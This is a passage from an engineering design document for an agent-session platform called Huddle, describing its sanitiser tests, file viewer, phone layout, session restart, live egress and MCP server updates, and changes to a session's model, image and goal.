    If a default-deny is ever added to the API's namespace, it must allow TCP
    443 to the internet except the private, loopback, link-local and cluster
    blocks (the proxy's own check stays the guard either way).
  Tests: `server/imageproxy_test.go` (an `httptest` TLS image host, a fake
  resolver, no internet), `ui/src/lib/externalImage.test.ts` and
  `ui/src/lib/components/SessionStream.externalImage.test.ts`.
  **Sanitiser proof (IMM-2934).** A single line of several hostile elements
  (`<picture>`, `<video poster>`, a styled `<div>`, `<link>`) once kept a
  `<video poster>`, `style=` and `<link>` in the unit tests. Run in real
  Chromium (`pnpm run test:browser` in `ui/`: vite bundles `renderMarkdown`,
  headless Chromium renders the shared corpus in `lib/markdownCorpus.ts` and the
  script fails on any surviving media, form control, `link`, `meta`, `style`,
  `srcset`, `poster`, `ping`, `formaction`, `srcdoc`, stray `href` or `url(` in a
  style) nothing survives, so that leak was happy-dom only: its NodeIterator
  skips the node after a removed one, so each pass leaves a sibling behind.
  `sanitize` now runs to a fixed point (cap 64 passes) instead of three, and the
  unit suite asserts the corpus is clean and stable. The cap is also reachable in
  real Chromium: a few hundred nested unclosed `<table><tr><td>` never settle
  (each pass re-parses and foster-parents). The message is then shown as escaped
  text, which fails safe, and its image markers are dropped so no `<img>` is
  drawn into it. The browser script needs a Chromium (`CHROME=` or one on PATH or
  in the Playwright cache) and is not in CI: the CI image has no browser.
- **SVG and the source of the above** are read with
  `fetch` (`readProjectFileHead`, one `Range: bytes=0-<cap>` request; the content
  route answers non-images as an octet-stream attachment, which `fetch` reads
  fine, so no API change) and shown as a Svelte text node in a `<pre>`; there
  is no `{@html}` of file content anywhere. SVG is never framed.
- **Images** (png, jpg, jpeg, gif, webp, avif, by extension) are an `<img>` on the
  content route, which the API answers inline only for those types. SVG is not
  an image here: the API serves it as an attachment and the viewer shows its
  source. An image that fails to draw falls back to a download.
- **Size cap** `VIEW_CAP_BYTES` (1 MiB). The request asks for cap+1 bytes; the
  size comes from `Content-Range`; a bigger file (or a 200 or chunked body
  with no usable length: the body is read through its reader and cancelled once
  cap+1 bytes have arrived) shows "too large"
  and a Download button. A 416 is an empty file.
- **Binary**: a NUL in the first 8000 bytes, or invalid UTF-8, shows "not text"
  and a Download button. A PDF is a download too (never opened in the app).
- Actions: Copy link (clipboard; says so if the browser refuses) and Download
  (the download route), plus Open full page and Show source for framed files. 44px targets. States as for the listing, plus loading.

## Phone layout (IMM-2405)

Huddle is used from a phone, so the page is laid out for 320px and up. One
breakpoint, `max-width: 640px` (the same as the menu bar in `app.css`), and
one touch-target token, `--touch: 44px`. The rules live in the component that
owns the markup, in a `@media` block at the end of its `<style>`; there are no
inline `style` attributes (the CSP is `style-src 'self'`).

- Grid columns are `minmax(0, 1fr)` so a long title or an unbroken token wraps
  rather than widening the page.
- The tab bar shares the width and scrolls inside itself, never the page.
- The thread is the page, not a bordered box, so the stream keeps its width.
  Stream rows wrap: a tool or thought label drops under the time and type.
  Prose is 16px; code, tables and JSON scroll inside their own boxes.
- The follow-up box stays sticky at the bottom, capped at 60dvh and
  scrolling inside itself, so with Options open or the keyboard up the stream
  keeps a strip above it (the viewport has `interactive-widget=resizes-content`).
  Fields are 16px so iOS does not zoom on focus.
- Queue actions and the redirect form stack; every control is at least 44px.

The primary buttons (Send, Start session) use `--accent`: they once used
`background: currentColor`, which resolved against their own white text.

## Session URLs (IMM-2401, IMM-2554)

Each session opens in the Sessions page at `/?session={sessionID}` (IMM-2496). The old
`/{project}/sessions/{sessionID}` URL redirects there (IMM-2554). Loading the URL fetches the
session by id. The Activity panel links to it as "Open session"; the activity view
stays as the secondary link.

## Waiting for you (IMM-2576)

While an agent holds a permission request or a question for the owner, the session shows it two ways: the bar pinned in the follow-up area just above the composer is the action surface (`WaitingBar.svelte`; a permission request has Allow and Deny there, a question has an Answer button that scrolls its card into view; it has no visible label, only the landmark name), and one line through the live region the first time each request is seen (`Announcer.observeWaiting`). `waitingFor` in `sessionState.ts` reads the live tree: answered requests and a lost harness do not count.

## The minimal comms area (IMM-2586)

Everything under the stream (`FollowUpBox.svelte`) is two lines at rest, idle with nothing waiting, on a phone and on desktop: one status line and the composer. In order, top to bottom: the **status line** (`StatusRow.svelte`), the waiting bar (`WaitingBar.svelte`, which renders nothing and adds no padding or border unless a prompt or question waits), the composer.

- **One status line.** The left side (`lead`) is Stop while a turn runs (`StopTurn.svelte`; what the agent is doing moved to the end of the stream, IMM-2854), with the one word saying why the composer takes nothing ("Ended", "Queued") after it. The right side is the icons, in order: Auto, context, filters, agents. The row never wraps; the status text is what gives way, and on a phone Stop is an icon (its name stays "Stop turn") and the context button drops its bar and keeps the percentage.
- **No model or image in the row.** The model (with its provider) is in the context button's title; the dialog it opens shows the model and the image the session runs, with the token count and Compact.
- **Composer.** `Composer.svelte` with `inline`: one line that grows with its text up to 30% of the viewport, Send as an icon inside the field's right edge, the label read by screen readers only (the field is still named "Follow-up", Send is still named "Send"), no separate box. The new-session form keeps the full form.
- Phone-width visuals were not checked in a browser; the structure, order and rules are pinned by component tests (`minimalComms.test.ts`, `sessionsPhone.test.ts`).

## Stale permission requests (IMM-2588)

A `permission_requested` that nothing holds any more shows as one folded line, never as a card with Allow. `ui/src/lib/staleRequests.ts` decides, from data the page already has: the live view's held requests (a held request is never stale, answered or not), the agent's state, and the time between events.

- A request with a resolution is settled already. A held one stays whole.
- Unheld and the agent is stopped, failed or lost, the harness is lost, the session is not in flight or is gone: stale at once ("agent stopped", "lost contact").
- Unheld, and its sub-agent is absent from the tree (swept after it ended): stale once a later event of the same agent exists, an older request than the opening stretch (history paging), or any event 30 seconds later. A request that has only just arrived stays whole until then, because the events and the view are read separately.
- Unheld, agent up: "no longer waiting" under the same evidence.
- A live session with no view (a launch, a reconnect) or before the first read: nothing is stale.

`foldToolCalls` takes the result and folds such a request, and a started tool whose agent is gone, as settled (not failed). The fold is always on (IMM-2592); with the Tool uses switch off the whole call is hidden, unless a prompt of it is still held, and the history auto-load stall (IMM-2590) counts the entries after that filter, so a stretch of only hidden calls stops the automatic loading and the reader asks for more. An expanded fold reads its decisions and results from its parts, and the waiting bar shows the whole input (wrapped, with a note when cut) and keeps Allow and Deny off for a request it has answered until the view drops it.

## Restart a session (IMM-2641)

A harness's environment, system prompt, pod resources and network rules are fixed when it launches, so a project secret, instruction text, image resource or network rule changed afterwards never reaches a running session. **Restart** is the way to apply them without starting a new session.

- **Route.** `POST /api/v1/projects/{projectID}/sessions/{sessionID}/restart`, rights as Stop (`AgentMessages: Create`; a participant, IMM-2606, may). It is Stop followed by a reopen (`SessionAPI.Restart`, `reopenStopped`, `server/sessionrestart.go`): the harness ends (a turn in flight and any sub-agent end with it, queued messages are dropped as a stop drops them), and the session is written idle with `summary.end_reason` `restart`. History and the SDK session are kept.
- **The launch is lazy, as a resume's is.** The owner's request said "relaunches it at once". Nothing is launched by the route: a harness launched with no message to send has no turn to complete, so the run would read running with nothing to do. The next message relaunches it (the ordinary resume), and that launch opens the secrets, instructions, image resources and network rules as they are then (`resume` in `server/sessions.go`). The session reads idle, with no harness, until then.
- **The mode is kept** by the recorded `restart` reason (see *Relaunch resets to Ask* above).
- **Window.** Between the stop and the reopen the row reads stopped for a moment, so a message sent in it gets 409. A failure after the stop leaves it stopped: Resume reopens it, and that relaunch resets to Ask.
- **409** for a single-reply session (refused before anything is stopped), one that has already ended (stopped or failed; a stopped one is reopened with Resume), or one in flight on another server (as Stop).
- **The hint.** The session read carries `settings_changed` (absent unless true) while its harness runs on this server and a project secret (a set or a delete), the project's or organization's instructions, the project's network rules, or the session's image (its resources) changed after the run launched: `ProjectSettingsChangedAt` takes the newest `project_audit_events` row of kind `secret`, `instructions` or `egress`, `organization_audit_events` row of kind `instructions` (not `email`: an organization's email backend is read when mail is sent, not at launch, so a restart applies nothing), or `harness_images.updated_at`, and the run's own start time is the launch time. Nothing is polled and no value is compared. Network rules (`egress`) count too (IMM-2909), although a change also reaches a running session's NetworkPolicy at once (IMM-2771, "Egress" below): the note offers a restart, which is a fresh launch on the current rules. The change time is the database's and the launch time is the server's clock, so a skew of moments can tip a change made right at the launch either way; it is only a hint. A session with no run here reads no hint: its next launch reads everything as it is.
- **UI.** The session view's comms area shows "Project settings changed. Restart to apply." with a Restart button when `settings_changed` and a harness is up (`FollowUpBox`, `RestartSession.svelte`), and the Agents dialog's header carries Restart (there is no per-session actions menu in the session view; the Sessions list rows have none either). While a turn is running it asks first: "This ends the current turn and stops any running sub-agents. Nothing runs until your next message." The controller applies the answer to the open session (`restart`, `adopt`). After a restart (idle, no harness, `summary.end_reason` `restart`, so it survives a reload) the composer area shows "Restarted. Your next message starts it with the current settings." and the placeholder says the same (`restarted`, `RESTARTED_NOTE`). Rights are not read in the UI: a refusal shows as "You do not have permission to do that."
- **Resume in the session view.** A stopped session (not single-reply, not failed) shows a Resume button in place of the composer, using `POST .../resume` (`SessionController.resume`). Both it and a resume from Closed apply to the open session: the controller adopts the answer, and the dashboard's Closed resume calls `reread()` on the open controller, so the composer enables at once (before this the open session kept its stopped copy, `resumable()` needs idle or interrupted, and the box stayed disabled until a reload).
- **Tests.** `server/sessionrestart_test.go` (Auto kept, mid-turn, token stays Ask, stop then resume resets, the relaunch reads the new secrets, refusals, the hint) and `ui/src/lib/components/sessions/restartSession.test.ts`.

## Project configuration changes and running sessions (IMM-2767)

Owner decision (2026-11-25): a change to a project's configuration should reach a running session without a restart wherever that is feasible. Today every per-session fact is fixed at launch, and Restart (above) is the only way to apply a change. This section is the spike's result: per surface, whether it can go live, how, and what it costs. Nothing here is built yet; the follow-up issues are listed in IMM-2767. Threat model: two trusted users, so a change reaching a run a few seconds late, or a call already in flight finishing under the old rule, is acceptable.

| surface | goes live? | mechanism | cost |
| -- | -- | -- | -- |
| Egress allow-list (services, CIDR, internet, provider addresses) | Yes | the API rebuilds the launch's NetworkPolicy and updates it in place; Cilium enforces the new rules | admin change to RBAC and admission, a driver method, a push like the permission rules' |
| MCP servers: edit, disable, remove | Already, at call time | the proxy reads the server per call | none; removal leaves the tools listed until the add path below |
| MCP servers: add | Yes | a new ToHarness message; the harness calls the SDK's `Query.setMcpServers` | proto, harness and server work; one SDK behaviour to probe first |
| Session context (IMM-2766) | Yes for a file, next query for the system prompt | a new ToHarness message; the harness rewrites the file | small, after IMM-2766 lands |
| Agent instructions (system prompt) | Next launch | the SDK has no system prompt setter | none; stays on the Restart hint |
| Secrets | No (known limitation) | env, read once at pod start | none now; files are a future option |
| Kubernetes access | Already | RoleBindings on the project's ServiceAccount | none |
| Personal MCP launch rules (IMM-2747, IMM-2782) | Not needed: the servers stay listed and each call is judged by the turn's requester | one check per call in the proxy | none |

### Egress

- **One policy per launch, owned by the driver.** `Driver.Start` (`harness/runtime/kube/kube.go`) creates one NetworkPolicy per launch, named `harness-<launch hash>` like the pod, selecting the pod by its `huddle-go/launch` label, with an owner reference to the pod. `Driver.NetworkPolicy(launchID, spec)` is a pure function of the launch id and the spec, so a live update is: rebuild from a spec carrying the project's current `ServiceEgress`, `InternetEgress` and `ProviderEgress`, then update the object by name. Every egress shape (the in-cluster rules, IMM-2761's whole-namespace and whole-cluster rules, IMM-2762's CIDR rules and IMM-2763's Kubernetes API rule) goes through that one builder, so all of them go live together.
- **RBAC refuses it today.** `charts/huddle-platform/templates/agents-rbac.yaml` gives the API `create` and `delete` on `networkpolicies` and nothing else, so an update is 403.
- **Admission does not check an update, which is the bigger point.** `huddle-go-api-harness-netpols` in `charts/huddle-platform/templates/agents-policy.yaml` matches `operations: [CREATE, DELETE]`. If RBAC gained `update` alone, an update would pass with no check at all, so the two changes must land together and admission first. Adding `UPDATE` to the operations is enough: every validation is written `request.operation == 'DELETE' || (...)` over `object`, and the `np` variable is `oldObject` only for a DELETE, so each CREATE check applies unchanged to the updated object. The name cannot change on an update, and the podSelector check already pins the policy to its own launch hash. Both are admin changes the owner applies, with `deploy_agents_cel_test.go` cases for UPDATE.
- **The push.** The model is `pushProjectRules` (`server/permissionrules.go`): on a write to the project's allow-list or internet toggle, read the plan as a launch would (`withProjectEgress` in `server/sessions.go`), then for each run in `activeOfProject` send the whole spec through the hub to the driver, serialized per project so the newest list is the last one sent. A narrowing that cannot be applied must not leave a pod with a rule that no longer exists, so that run is stopped, as an undeliverable rule deletion stops one today; a widening that fails is only reported. The run then leaves an `egress` notice ("Network rules updated") and the `egress` audit kind stops setting `settings_changed`. The API runs one replica (`replicas: 1` in both `api.yaml`), so `activeOfProject` sees every run outside a rollout. The local driver has no egress and ignores it.
- **Built (IMM-2771).** `Driver.UpdatePolicy` (`harness/runtime/kube/kube.go`, the optional `runtime.PolicyUpdater`; `Session.UpdateNetwork` in the hub is the passthrough) runs the launch's egress checks, builds the rules with `Driver.NetworkPolicy` and replaces only the existing policy's spec by name, so the name, labels, annotation and owner reference stay as `Start` made them, and a policy that is gone or is not this launch's is refused. `server/egresspush.go`: `ProjectEgressAPI` calls `SessionAPI.EgressChanged` after an allow-list add or remove (a custom CIDR included) and after the internet toggle commits. It reads the plan with `withProjectEgress`, the code a launch uses, and sends each running run of the project (children included, since a child is a run of its parent's project) the run's own launch spec with only `ServiceEgress` and `InternetEgress` replaced, so the provider's addresses stay as the launch resolved them and the shape and floor are a launch's. One push at a time (`egressPushMu`, across projects: simpler than per project and pushes are short), so the newest list is the last applied; a run whose harness is still launching is caught up when its launch ends (`afterLaunch`). A change that leaves the rules as they were pushes nothing. A success posts an `egress_updated` notice. A failure is tried twice, logged, and posts `egress_update_failed`: a widening that fails leaves the old, narrower policy and the session running; a narrowing that fails, or a read of the rules that fails (not known to be a widening), stops the session, which a message resumes with the true rules, so no session keeps access the project removed. `settings_changed` counts `egress` audit rows always (IMM-2909; before that only when the server could not update a policy), whether or not the live update reached the run, and a run whose change did not reach it (`networkStale`: a failed widening, a discovery outage, an unavailable driver) keeps its Restart hint. The capability is asked of RBAC once at startup (`Driver.CheckPolicyAccess`, get and update on `networkpolicies`), so the API is restarted after the Role is applied; in fallback the launch hook does nothing and a change tells only runs whose launched rules differ; a push to an ended run (`ErrNotConnected`, `ErrHarnessGone`) says nothing; each run's update has its own 20s bound; and a plan carrying `egress_unavailable` (discovery down) is not pushed, since it would strip every Service rule, and the session is told to restart. The API's Role needs `get` and `update` on `networkpolicies` and admission must check UPDATE first: both are IMM-2770 (PR #471), owner-applied; until they are applied the startup check finds the verbs denied and live updates stay off (the old behaviour). After a successful policy update the run's `setSessionNetwork` (IMM-2776) re-sends session.md, so the file never claims access the policy does not grant; a failed update sends nothing.
- **Measured (IMM-2771, dev, 2026-11-26).** A narrowing cuts connections already open as well as blocking new ones: Cilium drops the packets, so the connection hangs and times out. A widening applies to new connections at once. The notices say so.

### MCP servers

- **Edits and removals are live at call time, not in the tool list.** The launch passes names only (`HUDDLE_MCP_SERVERS`, `mcpNames` in `launchSession`), and `mcpCheck` (`server/mcpproxy.go`) reads the server from the store on every call, so a changed URL or credential applies to the next call and a disabled or removed server is refused as not configured. Two gaps: the tools of a removed server stay in the model's tool list, and the harness caches a server's `tools/list` answer for the life of its in-process server (`createMcpServer` in `harnesses/claude/src/mcp.ts`), so an edit that changes the remote tool list is not seen until the next query.
- **An added server is refused twice.** The server's `r.mcpAllowed` is the launch set, and the harness's `McpBroker.servers` is read once from the env; `mcpUnconfigured` denies a tool of any other server in the PreToolUse hook.
- **The SDK supports adding and removing servers on a live query.** Agent SDK 0.3.322 (`harnesses/claude/package.json`) declares `Query.setMcpServers(servers: Record<string, McpServerConfig>): Promise<McpSetServersResult>` in `sdk.d.ts`: it "replaces the current set of dynamically-added MCP servers", disconnects removed ones, connects new ones, and accepts in-process SDK servers, which is what the harness registers. `McpSetServersResult` reports `added`, `removed` and per-server errors. Its siblings are `toggleMcpServer`, `reconnectMcpServer` and `mcpServerStatus`. The harness queries in streaming input mode (`prompt` is the runner's `Stream`), which these methods require. The package ships no changelog, so the version that introduced it is not established.
- **A stable proxy server with `tools/list_changed` is the worse path for adds.** The bundled CLI (2.1.322) does honour the notification: it registers a handler only when a server advertises `capabilities.tools.listChanged`, then logs "Received tools/list_changed notification, refreshing tools" and lists again (found with `grep -a -b -F` in the `claude-agent-sdk-linux-x64` binary; not run). But one server for every project server would rename every tool from `mcp__<server>__<tool>` to `mcp__huddle__<server>__<tool>`, which breaks `mcpServerOf`, the stored always-allow rules (keyed by the exact `mcp__<name>__<tool>`) and the per-server notices, and lengthens every tool name. The notification is still the right fix for the stale tool cache: advertise `listChanged`, drop the cache on a push and send `sendToolListChanged()`.
- **Built (IMM-2775).** `createMcpServer` declares `tools.listChanged`. The MCP SDK's `McpServer` already forces `listChanged: true` whenever a tools capability is declared, so the declaration is a pin rather than a change. Each in-process server registers a refresh with the `McpBroker`; `Runner.setMcpServers` calls `McpBroker.refreshTools()` on every McpServers push, which drops each live server's cached `tools/list` and sends one `notifications/tools/list_changed` (a server not connected yet swallows the send; one removed in the same push is forgotten). A list that was in flight across the push is answered but not cached. The bundled CLI's refresh on the notification is read from its binary, not run here; the tests use an in-memory MCP client.
- **Recommended mechanism.** A new ToHarness message carrying the session's whole set of server names, sent after Attached and on every change, behind a Hello capability, the same shape as `PermissionRules`. The harness makes the broker's set mutable, calls `setMcpServers` on the running query with the full set (the dispatch server included, since whether it counts as dynamic is not established) and uses the new set for every later query. The server makes `mcpAllowed` mutable under the run's lock and pushes on a project server's create, enable, disable and delete. A removal is refused at call time first, then unlisted, so a removed server is never callable in the gap.
- **Built (IMM-2773 harness side, IMM-2774 server side).** `server/mcppush.go`: a create, enable, disable or delete of an MCP server at any tier calls `SessionAPI.MCPChanged`, which recomputes each running run's servers with `launchMCPNames` (so the launch's tiers, overrides, personal-server and switch rules apply unchanged), replaces the run's `mcpAllowed` under its lock and pushes `ToHarness.McpServers` to a harness whose Hello advertised `live_mcp_servers`. A project change reaches the project's running runs, children included; an organization, install or personal change reaches every running run, and every change is pushed even when the list is as it was, since an edit of a server changes no name and the harness refreshes its tool list on any push (IMM-2775). A harness without the capability is sent nothing and its set only shrinks.
- **Unverified, so the first follow-up is a probe:** that `setMcpServers` with `type: 'sdk'` servers works mid-session, and that the model's next request lists the new tools. Probe it under `harnesses/claude/probes` against a fake API, never a live model.

### Session context

- **No existing message fits.** ToHarness has `prompt`, `snapshot_request`, `attached`, `permission_decision`, `question_answer`, `interrupt_turn`, `permission_rules`, `compact_context`, `dispatch_result`, `mcp_list_tools_result` and `mcp_call_tool_result` (`proto/huddle/harness/v1/harness.proto`). None carries configuration text. Prefixing the next prompt (as `[From <name>]` is) would work with no proto change, but it writes the context into the transcript on every change, so a new message is better.
- **Recommended.** A new replace-whole message with the session context, behind a capability. The harness rewrites the session context file IMM-2766 adds and, if that context is also in the system prompt, keeps it for the next query. The system prompt is `options.systemPrompt.append`, set per query (`runner.ts`), and the SDK's `Query` has no method to change it (its methods include `setModel`, `setPermissionMode`, `applyFlagSettings`, `setMcpServers`, none for the system prompt). So the file goes live and the system prompt applies at the next query or launch.
- **Built (IMM-2776).** `ToHarness.SessionContext` and `live_session_context` (docs/harness-contract.md). `sessionRun.refreshSessionContext` re-renders from the run's launch facts plus the change; `refreshRunMCP` (the MCP push, IMM-2774) calls `setSessionMCP`; `setSessionNetwork` is the hook the egress push (IMM-2771) must call, since no network change path is on main yet. Agent instructions are not in `session.md`.
- **Agent instructions stay on the Restart hint.** They are system prompt text (`HUDDLE_AGENT_INSTRUCTIONS`), so they cannot change inside a query; the `instructions` kind keeps setting `settings_changed`.

### Secrets (known limitation)

Launch-only, by owner decision (2026-11-25). The driver writes the project's secrets into the launch's Secret (`Immutable: true`), the pod reads it with `envFrom`, and admission requires exactly that: one `envFrom` of the pod's own Secret and no `valueFrom`. A process's env cannot change, and the harness passes its env to each SDK query, so a change applies at the next launch, with the `settings_changed` hint. The future option is files: a mutable Secret mounted as a volume (not `subPath`), which the kubelet refreshes, with admission and RBAC (`update` on Secrets) changed to match and the scrubber told the new values. No build issue for now.

### Kubernetes access

Live already. Every session pod launches with its project's ServiceAccount (IMM-2763, #458), and Huddle grants no RBAC: the owner's RoleBindings on `system:serviceaccount:<agents ns>:proj-<id>` take effect on a running pod at once, and removing a binding removes the access. There is no opt-in step and no gap. The API server egress rule IMM-2763 adds is an egress rule and goes live with the egress work above.

### Personal MCP launch rules (IMM-2747, IMM-2782)

A session lists its starter's personal servers (unless the session is unattended or an `allow_personal_mcp` switch is off) and keeps them in its list whoever joins or leaves. The first design detached them when a second person was in the session (IMM-2747, IMM-2777, IMM-2778); it was replaced by one check per call. A `my_*` call goes through only when the requester of the current turn owns the connection (`sessionRun.mcpCheck`, `server/mcprequester.go`). The requester is read from the run's own messages (`turnAuthorsLocked`): the authors of the messages the agent has taken in and not finished, the latest message given to the harness for a turn it began itself, a project token's creator for a token's message, and for a child the parent's requester at dispatch. The harness carries nothing new: a call names no turn, so the server uses what it already tracks for each message (`sent`, `consumedAt`, `done`). No migration: the table `session_personal_mcp` of the old opt-in is unused and left in the schema. The rules and the table of requesters are in `docs/mcp-servers.md`, *Personal servers in a session*.

## Change a session's model (IMM-2716)

A session's provider and model are chosen at create and stored on its row. **Change model** moves a session to another allowed provider and/or model and keeps its history.

- **Route.** `PUT /api/v1/projects/{projectID}/sessions/{sessionID}/model` with `{provider_id, model}` (`provider_id` by id or name; `model` alone keeps the session's provider; `provider_id` needs `model`), `SessionAPI.ChangeModel` in `server/sessionmodel.go`. Rights as Stop and Restart (`AgentMessages: Create`; a participant may). The choice passes `checkChoice`, the checks of a create (the provider, the project's allowed providers, `allowed` models including the upstream list): 422 otherwise, and nothing is stopped or written.
- **Running vs not.** A session whose harness runs here is restarted by the same request: Restart's Stop, then the choice written on the stopped row, then the reopen with `end_reason: restart`, so the permission mode is kept (a turn in flight, and any sub-agent running with it, ends as a stop ends it; queued messages are dropped). A session with no harness (idle, interrupted or stopped) only has the choice stored, under the resume mark; it applies at the next launch or resume, and a stopped one stays stopped. A repeat of the choice it already has answers 200, writes nothing and restarts nothing.
- **History.** The relaunch passes the same `HUDDLE_SESSION_ID`, and the claude harness resumes the SDK transcript it finds under that id in the project's sessions volume (`harnesses/claude/src/session.ts`, `chooseSession`). The transcript is keyed by session id and working directory, not by provider or model, so history comes along across a change of model and of provider. Only the provider and model environment differ (`HUDDLE_MODEL`, the provider's address and credential). The server test pins the id and the new model on the relaunch with the fake driver. **Unverified, and not testable without a live model call:** whether an upstream accepts every block of a transcript written by another model (for example signed thinking blocks sent to a different provider); if a provider refuses it, the next turn fails with that provider's error and the session can be moved back.
- **Edges.** The stored path also lists the session's harnesses, as Stop of a dormant session does: one still up elsewhere (an idle session on another server, or one shutting down) is 409 "try again" and nothing is written. An unattended session restarted by a running change is left idle like any restarted one, and a failed write after the Stop leaves the session stopped (Resume reopens it, and the mode then resets), the same as Restart. The status re-check after Stop is near-equivalent to the SQL fence, which refuses the write anyway.
- **Atomic write and audit.** `ChangeSessionModel` (`db/query/sessions.sql`) updates the row and writes the audit row (`project_audit_events`, kind `session_model`, action `set`, subject `session <id>: <old provider>/<old model> to <new provider>/<new model>`, migration 000039) in one statement, fenced on the generation and on the choice that were read, and only for idle, interrupted or stopped rows. `updated_at` is not moved. 409 when it matched nothing: ended (failed), in flight on another server, or moved meanwhile.
- **Notice.** A stored notice `model_changed` ("Model changed from X to Y", X and Y as provider/model) is the session's next event. It does not name the person: the server holds no display name for an actor (clients resolve ids with `GET /api/v1/users`), so the actor is recorded only in the audit row.
- **Children.** A sub-agent already running keeps the model it was dispatched with (it is its own session). A dispatch reads the parent's stored provider and model when it arrives (`createPlan`, IMM-2653), so one dispatched after the change runs on the new model; a dispatch cannot name a model.
- **UI.** Change model is a small text link under the message input (IMM-2790), whose text is the session's current model; clicking it opens a small menu of the project's allowed provider/model pairs with the current one ticked (`ui/src/lib/components/sessions/ChangeMenu.svelte`, a menu button as the Activity panel's ellipsis menu: arrows, Home, End, Escape and Tab, outside click, focus back to the link, scrolled into view, 44px items; it opens upward). The choices are read each time the menu opens. Picking another pair changes it at once, or asks first when a turn is running ("This ends the current turn and any running sub-agents"); a change to another provider then shows a line that it may not accept the history; the server's refusal text shows under the links. The Context dialog shows the model read-only with a hint to the links. The Agents dialog has no Change model button (it keeps Restart). A stopped session has no composer, so both links show beside its Resume note; the server accepts the change on a stopped session. Not offered for a single-reply or failed session. `ChangeModel.svelte`, placed by `FollowUpBox.svelte`. Phone-width visual: see the PR for the headless check.
- **Tests.** `server/sessionmodel_test.go` and `ui/src/lib/components/sessions/changeModel.test.ts`.

## Change a session's image (IMM-2780)

A session runs the image it first launched with (`docs/harness-images.md`). **Change image** moves a session to another image the project allows and keeps its history. It mirrors Change model and shares its path: nothing is forked.

- **Route.** `PUT /api/v1/projects/{projectID}/sessions/{sessionID}/image` with `{image_id}`, `SessionAPI.ChangeImage` in `server/sessionimagechange.go`. Rights as Stop, Restart and Change model (`AgentMessages: Create`). The image passes `createImage`, the check of a create: one the project allows, which is one the catalog still holds (422 naming `body.image_id` otherwise, so an image removed from the project and one deleted from the catalog are both refused). An empty `image_id` is 422: it does not mean the project's default here. 409 as Change model: single-reply, ended (failed), in flight on another server, moved meanwhile.
- **Running vs not.** `changeLaunchRestart` and `changeLaunchStored` in `server/sessionmodel.go` are the one implementation of both paths, taking the write as a parameter (Change model's `writeModel`, this change's `writeImage`). A session with a harness here is stopped, the image written on the stopped row, then reopened with `end_reason: restart` (permission mode kept; a turn in flight and any sub-agent running with it end as a stop ends them). A session with no harness only has the image stored, and a stopped one stays stopped.
- **What is stored.** The image's id and its **current** catalog reference, written together, since every launch runs the stored reference (`sessionImage`). So choosing the image a session already runs, after the Admin moved its catalog row to a new digest, re-pins it to the new digest. The stock image is stored as the stock id and keeps following the deploy: choosing stock when already on stock changes nothing, whatever stale reference is stored. Anything else already on the session's image is a 200 that writes nothing.
- **History.** The relaunch passes the same `HUDDLE_SESSION_ID` and the harness resumes the SDK transcript under that id on the project's sessions volume, which is keyed by session id and working directory and not by image, so history comes along. The relaunch also reads the new image's pod resources (`withImageResources`).
- **Atomic write and audit.** `ChangeSessionImage` (`db/query/sessions.sql`) updates the row and writes the audit row (`project_audit_events`, kind `session_image`, action `set`, subject `session <id>: <old image> to <new image>`, image names, or the stored reference when the old image is no longer allowed; migration 000054 adds the kind) in one statement, fenced like `ChangeSessionModel` on the generation and on the image id and reference that were read, only for idle, interrupted or stopped rows. `updated_at` is not moved.
- **Notice.** A stored notice `image_changed` ("Image changed from X to Y") is the session's next event. The actor is only in the audit row.
- **Revoked image.** A session whose current image was deleted from the catalog cannot resume (`image_revoked`), but it can be moved: the change writes a catalog image the project allows, and the resume check then passes.
- **Children.** A sub-agent already running keeps the image it was dispatched with. A dispatch reads the parent's stored image id when it arrives (`createPlan`, IMM-2653) and so runs the new image, unless its request names one.
- **UI.** Change image is a second small text link beside the model link under the message input (IMM-2790), whose text is the session's current image; its menu lists the project's allowed images with the current one ticked (a current image no longer allowed is kept in the list, marked), and picking one changes it, asking first while a turn runs, as Change model does (`ChangeImage.svelte`, the same `ChangeMenu.svelte`). The Context dialog shows the image line read-only.
- **Tests.** `server/sessionimagechange_test.go`, `db/session_image_test.go` and `ui/src/lib/components/sessions/changeImage.test.ts`.

## A session's goal (IMM-3057)

A session can have a **goal**: a short objective and free-text criteria that say it is done. The people in the session set, edit and clear it at any time. An agent may only propose a goal (a later story) and report an outcome. IMM-3058 runs it: the harness holds the agent to the goal with a Stop hook (below).

- **Routes.** `GET`, `PUT` and `DELETE /api/v1/projects/{projectID}/sessions/{sessionID}/goal` (also under `/conversations`), `SessionAPI.GetGoal`, `SetGoal` and `ClearGoal` in `server/sessiongoal.go`. `GET` needs `AgentMessages: Read` (the right the events take) and a participant of the session or a Project Manager. `PUT` and `DELETE` need `AgentMessages: Create`, the right sending a prompt takes, and then only the person who started the session or a Project Manager (`requireStarter`): another participant, or a person outside the session, is 403. A project token may change the goal only of a session it started; on a person's session it is 403 (`goalOwnerSession`). `GET` answers `{"goal": {...}}`, with `goal` null when the session never had one. `PUT {objective, criteria}` sets or edits: the status goes back to `active` and the evidence and reason are cleared, so an edit starts the goal over, even after it was met or blocked. `DELETE` sets the status to `cleared` and keeps the objective; clearing a cleared goal, or none, changes nothing.
- **Limits.** The objective is trimmed, then 1 to 300 characters on one line (no control character). The criteria are optional, trimmed, at most 4000 characters, with newlines and tabs allowed and no other control character. Evidence and reason are at most 4000. A bad value is 422 naming `body.objective` or `body.criteria`. The same limits are CHECK constraints on `session_goals` (migration 000102), which is a table of its own keyed by the session and deleted with it.
- **Status.** `active`, `met` (with the agent's `evidence`), `blocked` (with the agent's `reason`) or `cleared`. `updated_by` is the person who last set or cleared it, or the agent that recorded the outcome.
- **At create.** `POST .../sessions` takes `goal: {objective, criteria}`, checked as a `PUT` is before anything is stored, and part of the idempotency digest when sent.
- **Outcome.** `SessionAPI.RecordGoalOutcome(ctx, sessionID, expected, status, text, by)` records `met` (text is the evidence) or `blocked` (the reason). It has no route: the harness story calls it. `expected` is the `updated_at` of the goal the report is about, as `GET` returned it. The UPDATE matches it as well as `status = 'active'`, so a report for a goal the owner has since edited, cleared or already seen an outcome for finds no row (`ErrNoActiveGoal`) and never lands on a newer goal.
